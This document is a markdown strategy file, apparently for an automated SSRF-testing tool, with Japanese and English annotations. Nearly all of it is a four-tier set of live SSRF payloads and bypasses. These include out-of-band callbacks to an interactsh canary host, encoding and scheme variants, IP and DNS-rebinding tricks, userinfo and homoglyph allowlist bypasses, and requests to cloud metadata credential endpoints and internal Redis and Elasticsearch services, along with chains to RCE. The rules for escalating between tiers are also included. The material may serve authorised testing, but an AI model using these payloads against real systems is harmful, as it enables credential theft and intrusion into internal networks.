---
type: ssrf
max_iterations: 4
---

# SSRF Refinement Strategy

## Tier 1: Canonical OOB

```
# Direct FQDN
https://{CANARY}.interactsh.com/probe
http://{CANARY}.interactsh.com/probe

# Different scheme
https://{CANARY}.interactsh.com
http://{CANARY}.interactsh.com:80
```

**成功条件**: oracle signal-a (OOB callback) confirmed。
**次 tier トリガー**: 60s 以内に callback なし AND status 400 OR status は正常だが no callback。

## Tier 2: URL Encoding / Scheme Variants

```
# URL encoding
https%3A%2F%2F{CANARY}.interactsh.com%2F
https://{CANARY}.interactsh%2ecom/

# Scheme variation
gopher://{CANARY}.interactsh.com/
dict://{CANARY}.interactsh.com/
file://{CANARY}.interactsh.com/
ldap://{CANARY}.interactsh.com/
ftp://{CANARY}.interactsh.com/

# Double URL encoding
https%253A%252F%252F{CANARY}.interactsh.com%252F
```

**成功条件**: encoded variant で callback 受信。
**次 tier トリガー**: 全 encoding で no callback。

## Tier 3: IP / DNS Tricks / Allowlist Bypass

```
# IP representations
http://127.0.0.1/   →  http://0.0.0.0/ , http://127.1/ , http://2130706433/
http://169.254.169.254/latest/meta-data/   →  http://[::ffff:a9fe:a9fe]/

# DNS rebinding
http://{rebinding_host}/  (自前の DNS server で 1.1.1.1 → 127.0.0.1 に切り替え)

# Open redirect chain
https://target.com/redirect?url={CANARY}.interactsh.com

# Userinfo abuse
https://target.com@{CANARY}.interactsh.com/
https://{CANARY}.interactsh.com#@target.com/

# IDN homoglyph
https://tаrget.com/ (Cyrillic 'a' in target.com)

# Short URL
https://bit.ly/ssrf123 → {CANARY}.interactsh.com
```

**成功条件**: IP 直接 / rebinding / redirect chain で callback。
**次 tier トリガー**: 5 variants で failed。

## Tier 4: Cloud Metadata / Internal Service / Chained

```
# Cloud metadata (credentials exfil)
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://100.100.100.200/latest/meta-data/ (Alibaba)

# Internal services
http://localhost:8080/actuator/env
http://localhost:6379/ (Redis, unauth)
http://localhost:9200/_cat/indices (Elasticsearch)

# Chain with another finding
- Blind SSRF + Log injection → RCE
- SSRF → internal API with weak auth → data exfil

# Second-order SSRF (via webhook config)
- Set webhook URL in profile → trigger the event → webhook fires to attacker
```

**成功条件**: oracle signal-b (cloud metadata) or signal-c (internal service) confirmed。
**尽きたら**: refuted_with_all_tiers。

## Tier Priority Rules

- **url_sanitization_block (r1)** → Tier 2 (encoding)
- **allowlist_enforcement (r2)** → Tier 3 (IP/DNS tricks)
- **blind_with_timing_hint (i1)** → Tier 3 (DNS rebinding)
- **redirect_based_ssrf (i2)** → Tier 4 (chain)
- **dns_rebinding_candidate (i3)** → Tier 3 DNS rebinding を直接
